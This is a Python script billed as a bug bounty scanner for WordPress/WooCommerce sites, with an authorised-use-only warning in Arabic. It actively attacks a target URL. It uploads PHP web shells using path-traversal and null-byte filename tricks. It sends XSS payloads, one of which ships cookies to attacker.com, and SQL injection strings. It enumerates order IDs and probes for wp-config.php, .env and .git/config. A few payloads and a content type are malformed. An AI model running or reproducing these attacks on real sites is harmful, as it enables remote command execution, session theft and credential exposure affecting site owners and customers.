#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Bug Bounty Security Scanner
تحذير: استخدم هذا السكربت فقط على المواقع المصرح لك باختبارها
"""

import requests
import argparse
import sys
from urllib.parse import urljoin
import time
import json

try:
    from colorama import init, Fore, Style
    init(autoreset=True)
except ImportError:
    # Fallback if colorama not installed
    class Fore:
        CYAN = RED = GREEN = YELLOW = BLUE = MAGENTA = ''
    class Style:
        RESET_ALL = ''
    def init(**kwargs):
        pass

# تفعيل الألوان
init(autoreset=True)

class SecurityScanner:
    def __init__(self, target_url, cookie=None):
        self.target_url = target_url.rstrip('/')
        self.session = requests.Session()
        self.vulnerabilities = []
        
        if cookie:
            self.session.headers.update({'Cookie': cookie})
        
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'ar,en-US;q=0.7,en;q=0.3',
            'Accept-Encoding': 'gzip, deflate'
        })

    def print_banner(self):
        banner = f"""
{Fore.CYAN}{'='*70}
  ____              ____                        _         
 |  _ \\            |  _ \\                      | |        
 | |_) |_   _  __ _| |_) | ___  _   _ _ __  | |_ _   _ 
 |  _ <| | | |/ _` |  _ < / _ \\| | | | '_ \\ | __| | | |
 | |_) | |_| | (_| | |_) | (_) | |_| | | | || |_| |_| |
 |____/ \\__,_|\\__, |____/ \\___/ \\__,_|_| |_| \\__|\\__, |
               __/ |                               __/ |
              |___/          Scanner              |___/ 
{Fore.YELLOW}Target: {self.target_url}
{Fore.CYAN}{'='*70}{Style.RESET_ALL}
"""
        print(banner)

    def log(self, level, message):
        colors = {
            'INFO': Fore.BLUE,
            'SUCCESS': Fore.GREEN,
            'WARNING': Fore.YELLOW,
            'ERROR': Fore.RED,
            'VULN': Fore.MAGENTA
        }
        timestamp = time.strftime('%H:%M:%S')
        print(f"[{timestamp}] {colors.get(level, '')}{level}{Style.RESET_ALL} - {message}")

    def add_vulnerability(self, vuln_type, severity, details):
        self.vulnerabilities.append({
            'type': vuln_type,
            'severity': severity,
            'details': details
        })
        self.log('VULN', f"[{severity}] {vuln_type} - {details}")

    # ==================== File Upload Testing ====================
    def test_file_upload(self):
        self.log('INFO', 'Testing File Upload Vulnerabilities...')
        
        payloads = [
            # PHP Shells
            ('data.php', 'application./x-php', '<?php system($_GET["cmd"]); ?>'),
            ('data.php', 'image/jpeg', '<?php system($_GET["cmd"]); ?>'),
            ('data.jpg.php', 'image/jpeg', '<?php system($_GET["cmd"]); ?>'),
            
            # SVG XSS
            ('logo.svg', 'image/svg+xml', 
             """<svg <script>alert</script></svg>"""),
            
            # Path Traversal
            ('../../../../evil1.php.jpeg', 'image/jpeg', '<?php system($_GET["cmd"]); ?>'),
            
            # Double Extension
            ('image.php%00.jpg', 'image/jpeg', '<?php system($_GET["cmd"]); ?>'),
            
            # Null Byte
            ('data.php\x00.jpg', 'image/jpeg', '<?php system($_GET["cmd"]); ?>'),
        ]
        
        upload_endpoint = urljoin(self.target_url, '/wp-admin/admin-ajax.php')
        
        for filename, content_type, content in payloads:
            try:
                files = {'misha_file': (filename, content, content_type)}
                
                self.log('INFO', f'Testing: {filename}')
                
                response = self.session.post(
                    upload_endpoint,
                    files=files,
                    timeout=10
                )
                
                if response.status_code == 200:
                    if 'error' not in response.text.lower():
                        self.add_vulnerability(
                            'Unrestricted File Upload',
                            'CRITICAL',
                            f'Successfully uploaded: {filename} - Response: {response.text[:100]}'
                        )
                
                time.sleep(0.5)  # Rate limiting
                
            except Exception as e:
                self.log('ERROR', f'Error testing {filename}: {str(e)}')

    # ==================== XSS Testing ====================
    def test_xss(self):
        self.log('INFO', 'Testing XSS Vulnerabilities...')
        
        xss_payloads = [
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert(1)>',
            '"><script>alert(document.domain)</script>',
            'javascript:alert(1)',
            '<svg/onload=alert(1)>',
            '<iframe src="javascript:alert(1)">',
            '<body onload=alert(1)>',
            '\'"><img src=x onerror=alert(1)>',
            '<script>fetch("http://attacker.com?c="+document.cookie)</script>',
            '<img src=x onerror="alert(String.fromCharCode(88,83,83))">',
        ]
        
        # اختبار في data attributes
        test_endpoints = [
            '/checkout/',
            '/my-account/wallet/',
            '/my-account/orders/',
        ]
        
        for endpoint in test_endpoints:
            url = urljoin(self.target_url, endpoint)
            
            for payload in xss_payloads:
                try:
                    # Test in GET parameters
                    params = {
                        'account_name': payload,
                        'account_number': payload,
                        'note': payload,
                        'search': payload
                    }
                    
                    response = self.session.get(url, params=params, timeout=10)
                    
                    if payload in response.text:
                        self.add_vulnerability(
                            'Reflected XSS',
                            'HIGH',
                            f'Payload reflected in: {url} - Payload: {payload}'
                        )
                    
                    time.sleep(0.3)
                    
                except Exception as e:
                    self.log('ERROR', f'Error testing XSS at {url}: {str(e)}')

    # ==================== IDOR Testing ====================
    def test_idor(self):
        self.log('INFO', 'Testing IDOR Vulnerabilities...')
        
        endpoints = [
            '/wp-admin/admin-ajax.php?action=download_cards&order_id=',
            '/wp-admin/admin-ajax.php?action=get_order&order_id=',
            '/my-account/view-order/',
            '/?download_order=',
        ]
        
        test_ids = [1, 2, 5, 10, 99, 100, 999, -1, 0]
        
        for endpoint in endpoints:
            for order_id in test_ids:
                try:
                    url = urljoin(self.target_url, f'{endpoint}{order_id}')
                    
                    response = self.session.get(url, timeout=10)
                    
                    # Check for successful access
                    success_indicators = [
                        'card-text',
                        'order-details',
                        'download',
                        'بطاقة',
                        'طلب'
                    ]
                    
                    if response.status_code == 200:
                        for indicator in success_indicators:
                            if indicator in response.text.lower():
                                self.add_vulnerability(
                                    'IDOR - Insecure Direct Object Reference',
                                    'CRITICAL',
                                    f'Accessed order #{order_id} at: {url}'
                                )
                                break
                    
                    time.sleep(0.3)
                    
                except Exception as e:
                    self.log('ERROR', f'Error testing IDOR: {str(e)}')

    # ==================== CSRF Testing ====================
    def test_csrf(self):
        self.log('INFO', 'Testing CSRF Vulnerabilities...')
        
        csrf_endpoints = [
            ('/wp-admin/admin-ajax.php?action=mishaupload', 'POST'),
            ('/wp-admin/admin-ajax.php?action=add_wallet_balance', 'POST'),
            ('/my-account/edit-account/', 'POST'),
        ]
        
        for endpoint, method in csrf_endpoints:
            try:
                url = urljoin(self.target_url, endpoint)
                
                # Check if CSRF token is required
                if method == 'POST':
                    test_data = {'test': 'csrf_test'}
                    response = self.session.post(url, data=test_data, timeout=10)
                else:
                    response = self.session.get(url, timeout=10)
                
                # Check for CSRF protection
                csrf_indicators = ['nonce', 'csrf', 'token', '_wpnonce']
                has_csrf = any(indicator in response.text.lower() for indicator in csrf_indicators)
                
                if not has_csrf and response.status_code != 403:
                    self.add_vulnerability(
                        'Missing CSRF Protection',
                        'MEDIUM',
                        f'No CSRF token found at: {url}'
                    )
                
                time.sleep(0.5)
                
            except Exception as e:
                self.log('ERROR', f'Error testing CSRF: {str(e)}')

    # ==================== SQL Injection Testing ====================
    def test_sql_injection(self):
        self.log('INFO', 'Testing SQL Injection...')
        
        sql_payloads = [
            "' OR '1'='1",
            "1' OR '1'='1' --",
            "' UNION SELECT NULL--",
            "1' AND 1=1--",
            "1' AND 1=2--",
            "admin'--",
            "' OR 1=1#",
            "1' ORDER BY 1--",
            "1' UNION SELECT NULL,NULL,NULL--",
        ]
        
        test_params = ['order_id', 'user_id', 'id', 'search', 'filter']
        
        for param in test_params:
            for payload in sql_payloads:
                try:
                    url = urljoin(self.target_url, '/wp-admin/admin-ajax.php')
                    params = {
                        'action': 'get_data',
                        param: payload
                    }
                    
                    response = self.session.get(url, params=params, timeout=10)
                    
                    # Check for SQL errors
                    sql_errors = [
                        'sql syntax',
                        'mysql_fetch',
                        'mysqli',
                        'sqlstate',
                        'warning: mysql',
                        'unclosed quotation',
                        'syntax error'
                    ]
                    
                    response_lower = response.text.lower()
                    for error in sql_errors:
                        if error in response_lower:
                            self.add_vulnerability(
                                'SQL Injection',
                                'CRITICAL',
                                f'SQL error found with payload: {payload} in parameter: {param}'
                            )
                            break
                    
                    time.sleep(0.3)
                    
                except Exception as e:
                    self.log('ERROR', f'Error testing SQL injection: {str(e)}')

    # ==================== Authentication Bypass ====================
    def test_auth_bypass(self):
        self.log('INFO', 'Testing Authentication Bypass...')
        
        protected_endpoints = [
            '/wp-admin/',
            '/my-account/orders/',
            '/my-account/wallet/',
            '/wp-admin/admin-ajax.php?action=get_user_data',
        ]
        
        for endpoint in protected_endpoints:
            try:
                url = urljoin(self.target_url, endpoint)
                
                # Test without authentication
                temp_session = requests.Session()
                response = temp_session.get(url, timeout=10, allow_redirects=False)
                
                if response.status_code == 200:
                    # Check if we can access protected content
                    protected_indicators = [
                        'dashboard',
                        'orders',
                        'wallet',
                        'admin',
                        'بطاقات',
                        'طلبات'
                    ]
                    
                    if any(indicator in response.text.lower() for indicator in protected_indicators):
                        self.add_vulnerability(
                            'Authentication Bypass',
                            'CRITICAL',
                            f'Protected endpoint accessible without auth: {url}'
                        )
                
                time.sleep(0.5)
                
            except Exception as e:
                self.log('ERROR', f'Error testing auth bypass: {str(e)}')

    # ==================== Information Disclosure ====================
    def test_info_disclosure(self):
        self.log('INFO', 'Testing Information Disclosure...')
        
        sensitive_files = [
            '/wp-config.php',
            '/wp-config.php.bak',
            '/.env',
            '/.git/config',
            '/phpinfo.php',
            '/info.php',
            '/readme.html',
            '/license.txt',
            '/.htaccess',
            '/robots.txt',
            '/sitemap.xml',
            '/wp-content/debug.log',
        ]
        
        for file_path in sensitive_files:
            try:
                url = urljoin(self.target_url, file_path)
                response = self.session.get(url, timeout=10)
                
                if response.status_code == 200:
                    sensitive_patterns = [
                        'DB_PASSWORD',
                        'DB_USER',
                        'database',
                        'password',
                        'api_key',
                        'secret',
                        'token'
                    ]
                    
                    response_lower = response.text.lower()
                    for pattern in sensitive_patterns:
                        if pattern in response_lower:
                            self.add_vulnerability(
                                'Information Disclosure',
                                'MEDIUM',
                                f'Sensitive file accessible: {url}'
                            )
                            break
                
                time.sleep(0.3)
                
            except Exception as e:
                self.log('ERROR', f'Error testing info disclosure: {str(e)}')

    # ==================== Generate Report ====================
    def generate_report(self):
        self.log('INFO', 'Generating Security Report...')
        
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.YELLOW}SECURITY SCAN REPORT")
        print(f"{Fore.CYAN}{'='*70}{Style.RESET_ALL}\n")
        
        if not self.vulnerabilities:
            print(f"{Fore.GREEN}✓ No vulnerabilities found!{Style.RESET_ALL}\n")
            return
        
        # Group by severity
        critical = [v for v in self.vulnerabilities if v['severity'] == 'CRITICAL']
        high = [v for v in self.vulnerabilities if v['severity'] == 'HIGH']
        medium = [v for v in self.vulnerabilities if v['severity'] == 'MEDIUM']
        low = [v for v in self.vulnerabilities if v['severity'] == 'LOW']
        
        print(f"{Fore.RED}CRITICAL: {len(critical)}{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}HIGH: {len(high)}{Style.RESET_ALL}")
        print(f"{Fore.BLUE}MEDIUM: {len(medium)}{Style.RESET_ALL}")
        print(f"{Fore.GREEN}LOW: {len(low)}{Style.RESET_ALL}\n")
        
        print(f"{Fore.CYAN}{'='*70}{Style.RESET_ALL}\n")
        
        for vuln in self.vulnerabilities:
            severity_color = {
                'CRITICAL': Fore.RED,
                'HIGH': Fore.YELLOW,
                'MEDIUM': Fore.BLUE,
                'LOW': Fore.GREEN
            }
            
            print(f"{severity_color[vuln['severity']]}[{vuln['severity']}] {vuln['type']}{Style.RESET_ALL}")
            print(f"  └─ {vuln['details']}\n")
        
        # Save to JSON
        report_file = f'security_report_{int(time.time())}.json'
        with open(report_file, 'w', encoding='utf-8') as f:
            json.dump({
                'target': self.target_url,
                'scan_time': time.strftime('%Y-%m-%d %H:%M:%S'),
                'total_vulnerabilities': len(self.vulnerabilities),
                'vulnerabilities': self.vulnerabilities
            }, f, indent=2, ensure_ascii=False)
        
        self.log('SUCCESS', f'Report saved to: {report_file}')

    # ==================== Run All Tests ====================
    def run_all_tests(self):
        self.print_banner()
        
        tests = [
            ('File Upload', self.test_file_upload),
            ('XSS', self.test_xss),
            ('IDOR', self.test_idor),
            ('CSRF', self.test_csrf),
            ('SQL Injection', self.test_sql_injection),
            ('Auth Bypass', self.test_auth_bypass),
            ('Info Disclosure', self.test_info_disclosure),
        ]
        
        for test_name, test_func in tests:
            print(f"\n{Fore.CYAN}{'='*70}")
            print(f"{Fore.YELLOW}Running: {test_name} Tests")
            print(f"{Fore.CYAN}{'='*70}{Style.RESET_ALL}\n")
            
            try:
                test_func()
            except Exception as e:
                self.log('ERROR', f'Failed to run {test_name} test: {str(e)}')
            
            time.sleep(1)
        
        self.generate_report()


def main():
    parser = argparse.ArgumentParser(
        description='Bug Bounty Security Scanner - استخدم فقط على المواقع المصرح لك باختبارها',
        formatter_class=argparse.RawDescriptionHelpFormatter
    )
    
    parser.add_argument('-u', '--url', required=True, help='Target URL')
    parser.add_argument('-c', '--cookie', help='Session Cookie for authenticated testing')
    parser.add_argument('--test', choices=[
        'all', 'upload', 'xss', 'idor', 'csrf', 'sqli', 'auth', 'info'
    ], default='all', help='Specific test to run')
    
    args = parser.parse_args()
    
    scanner = SecurityScanner(args.url, args.cookie)
    
    if args.test == 'all':
        scanner.run_all_tests()
    elif args.test == 'upload':
        scanner.test_file_upload()
    elif args.test == 'xss':
        scanner.test_xss()
    elif args.test == 'idor':
        scanner.test_idor()
    elif args.test == 'csrf':
        scanner.test_csrf()
    elif args.test == 'sqli':
        scanner.test_sql_injection()
    elif args.test == 'auth':
        scanner.test_auth_bypass()
    elif args.test == 'info':
        scanner.test_info_disclosure()
    
    scanner.generate_report()


if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n{Fore.YELLOW}[!] Scan interrupted by user{Style.RESET_ALL}")
        sys.exit(0)
    except Exception as e:
        print(f"\n{Fore.RED}[ERROR] {str(e)}{Style.RESET_ALL}")
        sys.exit(1)
